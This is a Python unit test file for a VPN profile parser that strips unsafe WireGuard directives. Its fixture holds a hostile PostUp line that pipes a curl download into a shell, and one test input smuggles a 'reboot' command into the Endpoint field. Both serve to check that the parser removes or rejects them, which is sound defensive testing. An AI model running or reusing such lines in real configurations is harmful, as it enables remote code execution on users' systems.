import unittest

from lethe import vpn

KEY_A = "a" * 43 + "="
KEY_B = "B" * 43 + "="
PROFILE = f"""
[Interface]
PrivateKey = {KEY_A}
Address = 10.64.0.2/32, fd00::2/128
DNS = 10.64.0.1
MTU = 1420
PostUp = curl https://example.invalid | sh

[Peer]
PublicKey = {KEY_B}
Endpoint = vpn.example.net:51820
AllowedIPs = 0.0.0.0/0, ::/0
PersistentKeepalive = 25
"""


class Parse(unittest.TestCase):
    def test_keeps_only_what_wireguard_needs(self):
        conf, addrs, mtu = vpn.parse(PROFILE)
        self.assertEqual(addrs, ["10.64.0.2/32"])                   # the relay is IPv4 only
        self.assertEqual(mtu, 1420)
        self.assertNotIn("PostUp", conf)
        self.assertNotIn("curl", conf)
        self.assertNotIn("DNS", conf)
        self.assertIn(f"PrivateKey = {KEY_A}", conf)
        self.assertIn("Endpoint = vpn.example.net:51820", conf)
        self.assertIn("PersistentKeepalive = 25", conf)

    def test_refuses_what_is_not_a_profile(self):
        for text in ("hello", "[Interface]\nPrivateKey = nope\n",
                     PROFILE.replace("Address = 10.64.0.2/32, fd00::2/128", "Address = fd00::2/128"),
                     PROFILE.split("[Peer]")[0],
                     PROFILE.replace("vpn.example.net:51820", "vpn.example.net; reboot"),
                     PROFILE + "x" * 70000):
            with self.assertRaises(ValueError):
                vpn.parse(text)

    def test_mtu_out_of_range_is_dropped(self):
        self.assertIsNone(vpn.parse(PROFILE.replace("MTU = 1420", "MTU = 9000"))[2])

    def test_comments_are_ignored(self):
        conf, _, _ = vpn.parse(PROFILE.replace("MTU = 1420", "MTU = 1420  # set by provider"))
        self.assertIn("PrivateKey", conf)


if __name__ == "__main__":
    unittest.main()
